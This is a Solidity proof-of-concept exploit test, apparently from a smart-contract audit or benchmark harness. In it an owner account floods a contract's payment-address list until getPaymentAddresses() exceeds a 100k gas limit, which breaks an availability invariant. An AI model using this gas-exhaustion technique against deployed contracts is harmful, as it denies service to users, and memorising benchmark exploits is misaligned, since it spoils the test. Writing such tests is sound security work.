// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9007_L03_r4 is ExhibitHarness {
    uint256 private addrCounter;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("broken_invariant", 1);

        address owner = address(this);
        _attacker(owner);

        // Seed one payment address (normal owner operation)
        blueprint.addPaymentAddress(address(0xBEEF));

        // Invariant: getPaymentAddresses is callable with 100k gas
        (bool okBefore, ) = address(blueprint).call{gas: 100000}(
            abi.encodeWithSignature("getPaymentAddresses()")
        );
        assertTrue(okBefore, "before should succeed");

        // Attacker (owner) adds many payment addresses over time
        _addManyPaymentAddresses(100);

        // Invariant broken: getPaymentAddresses is no longer callable with 100k gas
        (bool okAfter, ) = address(blueprint).call{gas: 100000}(
            abi.encodeWithSignature("getPaymentAddresses()")
        );
        assertFalse(okAfter, "after should fail");
    }

    function _addManyPaymentAddresses(uint256 count) private {
        for (uint256 i = 0; i < count; i++) {
            blueprint.addPaymentAddress(address(uint160(0x10000 + addrCounter)));
            addrCounter++;
        }
    }
}
